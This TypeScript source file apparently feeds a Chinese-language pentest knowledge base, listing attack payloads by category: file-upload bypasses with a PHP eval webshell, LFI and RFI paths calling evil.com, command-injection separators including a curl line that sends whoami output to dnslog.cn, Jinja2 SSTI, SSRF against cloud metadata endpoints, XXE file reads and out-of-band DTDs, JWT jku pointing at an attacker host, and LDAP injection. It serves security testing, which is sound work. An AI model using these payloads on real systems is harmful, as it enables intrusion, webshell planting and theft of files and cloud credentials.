import { PAT, wiki } from "../build";

export const FILE_RCE_ARTICLES = [
  wiki("file-upload", "文件上传 · 漏洞利用", "文件与路径", ["upload", "webshell", "绕过"], "前后端校验绕过与 WebShell 上传。", [
    { title: "① 检测点", description: "找上传接口与存储路径。", payloads: ["头像/附件/导入功能", "Content-Type 与扩展名校验方式"] },
    { title: "② 绕过手法", description: "双重扩展名、MIME、截断。", payloads: ["shell.php.jpg", "Content-Type: image/jpeg", "shell.php%00.jpg (旧系统)"] },
    { title: "③ 解析漏洞", description: "IIS/Apache/Nginx 解析配置错误。", payloads: ["shell.php.xxx", "上传 .htaccess 改解析", "user.ini 配置"] },
    { title: "④ 验证", description: "访问上传路径执行。", payloads: ["<?php @eval($_POST['c']);?>", "蚁剑/冰蝎连接测试（授权环境）"] },
  ], { chain: ["找接口", "绕过", "解析", "连接"] }),
  wiki("lfi-basic", "LFI · 本地文件包含", "文件与路径", ["lfi", "目录遍历", "etc/passwd"], "路径穿越读取敏感文件。", [
    { title: "基础 payload", description: "../ 穿越。", payloads: ["../../../etc/passwd", "....//....//etc/passwd", "/etc/passwd%00"] },
    { title: "PHP 封装器", description: "filter 读取源码。", payloads: [
      "php://filter/read=convert.base64-encode/resource=index.php",
      "php://input + POST body 代码",
      "data://text/plain,<?php phpinfo();?>",
    ] },
    { title: "日志包含", description: "access/error 日志投毒。", payloads: ["User-Agent 写入 <?php ...?>", "包含 /var/log/apache2/access.log"] },
  ], { references: [PAT.lfi] }),
  wiki("rfi", "RFI · 远程文件包含", "文件与路径", ["rfi", "远程包含"], "包含远程恶意脚本（需 allow_url_include）。", [
    { title: "探测", description: "远程 URL 包含。", payloads: ["http://target.com/page.php?file=http://evil.com/shell.txt", "?file=//evil.com/shell.txt"] },
  ]),
  wiki("path-traversal", "目录遍历 · 通用", "文件与路径", ["path", "遍历", "下载"], "下载/读取接口的路径参数。", [
    { title: "编码绕过", description: "多重 URL 编码。", payloads: ["..%2f..%2f", "..%252f..%252f", "%2e%2e%2f"] },
  ]),
  wiki("rce-cmdi", "命令注入 · 基础", "命令与模板注入", ["rce", "cmdi", "命令注入"], "管道符与命令拼接。", [
    { title: "分隔符", description: "多系统命令连接符。", payloads: ["; whoami", "| whoami", "& whoami", "`whoami`", "$(whoami)"] },
    { title: "绕过空格", description: "IFS 与重定向。", payloads: ["cat${IFS}/etc/passwd", "cat</etc/passwd", "{cat,/etc/passwd}"] },
    { title: "盲注", description: "时间/外带验证。", payloads: ["; sleep 5", "; curl http://dnslog.cn/$(whoami)"] },
  ]),
  wiki("ssti-jinja", "SSTI · Jinja2/Flask", "命令与模板注入", ["ssti", "jinja2", "flask"], "Python 模板注入探测与 RCE。", [
    { title: "探测", description: "{{7*7}} 回显 49。", payloads: ["{{7*7}}", "${7*7}", "<%= 7*7 %>"] },
    { title: "Jinja2 RCE", description: "沙箱绕过读配置。", payloads: [
      "{{config}}",
      "{{''.__class__.__mro__[1].__subclasses__()}}",
    ] },
  ], { references: [PAT.ssti] }),
  wiki("ssti-other", "SSTI · 多引擎速查", "命令与模板注入", ["ssti", "freemarker", "velocity"], "常见模板引擎探测 payload。", [
    { title: "引擎识别", description: "特征表达式。", payloads: [
      "Jinja2: {{7*7}}",
      "Freemarker: ${7*7}",
      "Velocity: #set($x=7*7)$x",
      "Thymeleaf: [[${7*7}]]",
      "Smarty: {7*7}",
    ] },
  ]),
];

export const SSRF_AUTH_ARTICLES = [
  wiki("ssrf-basic", "SSRF · 内网探测", "SSRF 与 XXE", ["ssrf", "内网"], "打内网、云元数据与协议。", [
    { title: "基础", description: "本机与 RFC1918。", payloads: ["http://127.0.0.1/", "http://192.168.1.1/", "http://10.0.0.1/"] },
    { title: "绕过", description: "IP 变形与 DNS。", payloads: ["http://2130706433/", "http://0x7f.0x0.0x0.0x1/", "http://spoofed.burpcollaborator.net"] },
    { title: "云元数据", description: "IAM 角色凭证（授权测试）。", payloads: ["http://169.254.169.254/latest/meta-data/", "http://100.100.100.200/latest/meta-data/"] },
    { title: "协议", description: "file/gopher/dict。", payloads: ["file:///etc/passwd", "gopher://127.0.0.1:6379/_..."] },
  ], { references: [PAT.ssrf] }),
  wiki("xxe-basic", "XXE · 外部实体注入", "SSRF 与 XXE", ["xxe", "xml"], "读文件、SSRF、盲 XXE。", [
    { title: "读文件", description: "DOCTYPE 实体。", payloads: [
      '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
    ] },
    { title: "盲 XXE", description: "外带 OOB。", payloads: [
      '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://evil.com/evil.dtd">%xxe;]>',
    ] },
    { title: "SVG/XInclude", description: "非标准入口。", payloads: ['<xi:include parse="text" href="file:///etc/passwd"/>'] },
  ], { references: [PAT.xxe] }),
  wiki("crlf", "CRLF 注入", "SSRF 与 XXE", ["crlf", "响应拆分"], "注入换行影响响应头。", [
    { title: "探测", description: "参数中 %0d%0a。", payloads: ["%0d%0aSet-Cookie: injected=true", "%0d%0aLocation: http://evil.com"] },
  ]),
  wiki("jwt-attacks", "JWT · 攻击面", "认证与授权", ["jwt", "认证"], "弱密钥、alg none、kid 注入。", [
    { title: "审计", description: "解析 Header/Payload。", payloads: ["alg=none 去签名", "RS256→HS256 密钥混淆", "弱密钥爆破 → PentKit JWT 破解"] },
    { title: "kid 注入", description: "jku/x5u 远程密钥。", payloads: ['{"kid":"../../dev/null"}', '{"jku":"http://evil.com/jwks.json"}'] },
  ]),
  wiki("session", "Session · 会话安全", "认证与授权", ["session", "cookie"], "固定、劫持与 Cookie 属性。", [
    { title: "检测", description: "Cookie 安全属性。", payloads: ["缺少 HttpOnly / Secure / SameSite", "Session ID 可预测", "登录前后 Session 未轮换"] },
  ]),
  wiki("idor", "越权 · IDOR/水平垂直", "认证与授权", ["idor", "越权", "bac"], "修改 ID 访问他人资源。", [
    { title: "水平越权", description: "同权限用户互访数据。", payloads: ["修改 user_id/order_id 参数", "UUID 可枚举性测试"] },
    { title: "垂直越权", description: "普通用户访问管理接口。", payloads: ["直接请求 /admin/api", "修改 role 字段/JSON 批量赋值"] },
  ]),
  wiki("oauth", "OAuth · 常见缺陷", "认证与授权", ["oauth", "sso"], "redirect_uri 与 state 校验。", [
    { title: "redirect_uri", description: "开放重定向劫持 token。", payloads: ["callback 参数改为 evil.com", "子域名/路径前缀绕过"] },
    { title: "state", description: "CSRF 绑定缺失。", payloads: ["省略 state 完成登录劫持"] },
  ]),
  wiki("ldap-injection", "LDAP 注入 · 基础", "认证与授权", ["ldap", "注入", "ad"], "登录框与搜索接口 LDAP 过滤绕过。", [
    { title: "探测", description: "通配符与逻辑运算。", payloads: ["*", ")(uid=*", "admin)(|(password=*))"] },
    { title: "利用", description: "认证绕过与信息枚举。", payloads: ["*)(uid=*))(|(uid=*", "(&(uid=admin)(userPassword=*)"] },
  ]),
];

export const API_ARTICLES = [
  wiki("graphql", "GraphQL · 安全测试", "API 与业务逻辑", ["graphql", "api"], "内省、批量查询、深度限制。", [
    { title: "内省", description: "获取 schema。", payloads: ["{__schema{types{name fields{name}}}}", "IntrospectionQuery 标准查询"] },
    { title: "滥用", description: "批量/嵌套 DoS。", payloads: ["深层嵌套查询", "alias 批量字段"] },
  ]),
  wiki("api-rest", "REST API · 测试清单", "API 与业务逻辑", ["rest", "api"], "认证、速率、批量赋值。", [
    { title: "清单", description: "API 渗透检查项。", payloads: ["BOLA/IDOR", "Broken Auth", "Mass Assignment", "Rate Limit 绕过", "敏感接口未授权"] },
  ]),
  wiki("logic-price", "业务逻辑 · 支付与优惠券", "API 与业务逻辑", ["逻辑", "支付", "并发"], "金额篡改、并发竞争。", [
    { title: "金额", description: "修改价格/数量参数。", payloads: ["price=0.01", "quantity=-1", "优惠券重复使用"] },
    { title: "并发", description: "条件竞争。", payloads: ["同时发起多次领取/转账", "burp 单包并发"] },
  ]),
  wiki("race", "条件竞争 · 通用", "API 与业务逻辑", ["race", "并发"], "限时一次的操作并发突破。", [
    { title: "方法", description: "last-byte sync / 单包并发。", payloads: ["Burp Turbo Intruder", "Python asyncio 并发请求"] },
  ]),
  wiki("http-smuggling", "HTTP 请求走私", "API 与业务逻辑", ["走私", "cl.te", "te.cl"], "CL/TE 不一致导致请求边界混淆。", [
    { title: "原理", description: "前后端对 Content-Length 与 Transfer-Encoding 解析不一致。", payloads: ["CL.TE: 前端用 CL 后端用 TE", "TE.CL: 前端用 TE 后端用 CL"] },
    { title: "检测", description: "Burp HTTP Request Smuggler。", payloads: ["发送畸形 TE 头", "观察响应时间差与队列行为", "走私访问 /admin 等内部路由"] },
  ]),
];
